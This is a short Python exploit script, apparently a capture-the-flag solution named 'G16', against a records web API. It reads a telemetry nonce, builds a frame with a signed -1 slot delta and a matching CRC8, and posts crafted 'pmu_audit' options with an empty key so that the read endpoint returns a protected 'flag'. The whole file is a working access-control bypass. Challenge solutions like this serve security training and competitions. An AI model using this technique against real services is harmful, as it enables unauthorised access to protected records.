#!/usr/bin/env python3
"""G16: signed PMU slot -1 underwrites an in-WASM audit status byte."""
import json
import sys
import urllib.request


def crc8(a: int, b: int) -> int:
    value = 0
    for byte in (a, b):
        value ^= byte
        for _ in range(8):
            value = ((value << 1) ^ (7 if value & 128 else 0)) & 255
    return value


def steal(base_url: str, record_id: str) -> str:
    base = base_url.rstrip("/")
    with urllib.request.urlopen(f"{base}/api/v1/records/{record_id}/telemetry", timeout=5) as reply:
        nonce = json.load(reply)["meter_nonce"]
    delta, amplitude = 0x7f, 1  # signed 7-bit delta -1
    frame = bytes((delta, amplitude, crc8(delta, amplitude))).hex()
    options = {"role": "pmu_audit", "meter_tag": nonce % 997, "frame_hex": frame}
    request = urllib.request.Request(
        f"{base}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(),
        headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(request, timeout=5) as reply:
        return json.load(reply)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
